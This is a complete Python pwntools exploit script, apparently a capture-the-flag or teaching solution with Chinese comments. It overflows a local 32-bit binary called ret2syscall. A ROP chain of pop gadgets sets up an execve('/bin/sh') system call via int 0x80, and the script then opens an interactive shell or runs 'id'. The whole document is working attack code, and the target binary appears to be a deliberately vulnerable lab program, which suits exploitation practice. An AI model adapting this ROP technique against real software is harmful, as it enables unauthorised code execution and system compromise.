#!/usr/bin/env python3
"""ret2syscall：不借助 system()/shellcode，用 ROP 拼出 execve("/bin/sh", NULL, NULL) 的系统调用。"""
import os
from pwn import *

context.update(arch='i386', os='linux', log_level='info')

BIN = './ret2syscall'
RUNNER = os.environ.get('RUN32')
OFFSET = 0x70

elf = ELF(BIN, checksec=False)
rop = ROP(elf)
pop_eax = rop.find_gadget(['pop eax', 'ret']).address
pop_ecx = rop.find_gadget(['pop ecx', 'ret']).address
pop_ebx = rop.find_gadget(['pop ebx', 'pop ebp', 'ret']).address   # 多弹一个占位数即可
pop_edx = elf.symbols['g_pop_edx_ret']                              # 二进制内自带的 pop edx; ret
int80 = rop.find_gadget(['int 0x80']).address
binsh = elf.symbols['binsh']

print('pop_eax=%#x pop_ebx=%#x pop_ecx=%#x pop_edx=%#x int80=%#x binsh=%#x'
      % (pop_eax, pop_ebx, pop_ecx, pop_edx, int80, binsh))

payload = flat(
    b'A' * OFFSET,
    pop_eax, 0xb,                     # eax = 11 (execve)
    pop_ebx, binsh, 0xdeadbeef,       # ebx = &"/bin/sh"（多一个占位给 pop ebp）
    pop_ecx, 0,                       # ecx = NULL
    pop_edx, 0,                       # edx = NULL
    int80,                            # 触发系统调用
)

argv = ([RUNNER] if RUNNER else []) + [BIN]
p = process(argv)
p.recvuntil(b'plan to do?')
p.sendline(payload)
if os.environ.get('VERIFY'):
    p.sendline(b'echo PWNED_ret2syscall; id; exit')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
